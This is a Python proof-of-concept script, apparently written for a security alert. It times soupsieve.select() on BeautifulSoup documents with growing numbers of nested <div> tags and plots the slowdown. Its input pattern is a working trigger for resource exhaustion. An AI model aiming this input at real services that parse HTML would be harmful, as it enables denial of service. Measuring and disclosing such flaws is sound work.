#! /usr/bin/env python

"""
Proof-of-concept for a performance issue in soupsieve library.

Demonstrates how the time taken by soupsieve.select() grows
exponentially with nesting depth of a CSS selector.
"""

# cf vuln description at https://github.com/jhanley634/ml-2026/security/dependabot/122

import time
from pathlib import Path

import bs4
import matplotlib.pyplot as plt
import pandas as pd
import seaborn as sns
import soupsieve as sv


def bench_at_depth(k: int = 200) -> float:
    """
    Benchmark soupsieve.select() performance with nesting depth K.
    """
    soup = bs4.BeautifulSoup("<div>" * k, "html.parser")
    t = time.process_time()
    sv.select("section div div div", soup)
    return round(time.process_time() - t, 3)


OUT_FOLDER = Path("~/Desktop").expanduser()


def bench() -> None:
    assert OUT_FOLDER.exists()
    results: list[dict[str, float]] = []
    k = 64
    while k <= 2**15:
        elapsed = bench_at_depth(k)
        print(f"{k=}\t  {elapsed=}")
        results.append({"k": k, "elapsed": elapsed})
        k *= 2

    plot(pd.DataFrame(results), OUT_FOLDER / "time_to_sieve.png")


def plot(
    df: pd.DataFrame,
    out: Path,
) -> Path:

    plt.figure(figsize=(10, 6))

    sns.lineplot(data=df, x="k", y="elapsed", marker="o", linewidth=2, markersize=8)

    plt.title("Soupsieve Performance: elapsed time at a given nesting depth")
    plt.grid(visible=True, alpha=0.3)

    plt.tight_layout()
    plt.savefig(out)
    plt.close()
    return out


if __name__ == "__main__":
    bench()
